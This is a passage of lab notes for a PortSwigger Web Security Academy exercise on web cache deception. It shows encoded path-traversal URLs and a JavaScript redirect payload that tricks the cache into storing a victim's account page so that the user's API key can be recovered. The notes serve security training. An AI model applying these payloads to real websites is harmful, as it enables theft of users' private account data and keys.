---
title: "Cheating Cache via Origin Server Side Normalization | PortSwigger"
description: >-
  Cheating Cache via Origin Server Side Normalization notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: shield-halved
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Cheating Cache via Origin Server Side Normalization

### Exploiting Origin Server Normalization for Web Cache Deception

{% embed URL="https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-origin-server-normalization" %}

#### Objective of the Lab

Recover the ** API key** from user **carlos** by abusing a **cache** behavior triggered by a normalization of URL by the **original server**.

#### Access

* Connection possible with: **wiener:peter**
* A list of delimiters is provided by the lab (delimiter list), but here the attack is mainly based on `../` and encoding.

### 1) Observation

* In the **`/resources`** directory, there is an active **caching**.
* The idea is, therefore, to pass a sensitive page (**`/my-account`**) for a "cachable" resource, using a **traverse path** that will be **normalized** by the original server.

<figure><img src="../../.gitbook/assets/image (81).png" alt=""><figcaption></figcaption></figure>

Example tested:

```bash
/resources/../my-account
```

<figure><img src="../../.gitbook/assets/{7AF1FB34-00D7-44D5-A8E7-7189C7B78048}.png" alt=""><figcaption></figcaption></figure>

### 2) Exploitation

#### Idea

1. Force the victim to load a URL that starts with **`/resources/`** (to trigger the cache).
2. Return to **`/my-account`** via `../` (or its encoded variant).
3. Store the answer in the cache under a key, then retrieve the hidden page.

{% code overflow="wrap" %}
```javascript
<script>
document.location = "https://0ad700ba030812cd804d126b00d800a7.web-security-academy.net/resources/../my-account/?jordan";
</script>
```
{% endcode %}

Based on your tests: **it doesn't work** in this state

<figure><img src="../../.gitbook/assets/{F01E230B-E798-4C4B-9FBB-B040ADAF802D}.png" alt=""><figcaption></figcaption></figure>

### 3) Contouring: Encode the Backend

You indicate that you need **URL-encode** the separator to make the original normalization work properly.

URL used:

```bash
/resources/..%2fmy-account?jordan
```

Payload final :

```javascript
<script>
document.location = "https://0ad700ba030812cd804d126b00d800a7.web-security-academy.net/resources/..%2fmy-account?jordan";
</script>
```

Result: server **interprets** URL as expected (normalization), allowing to continue cache attack

<figure><img src="../../.gitbook/assets/{27976277-F399-4799-B5A7-CD12ADDA2FB9}.png" alt=""><figcaption></figcaption></figure>
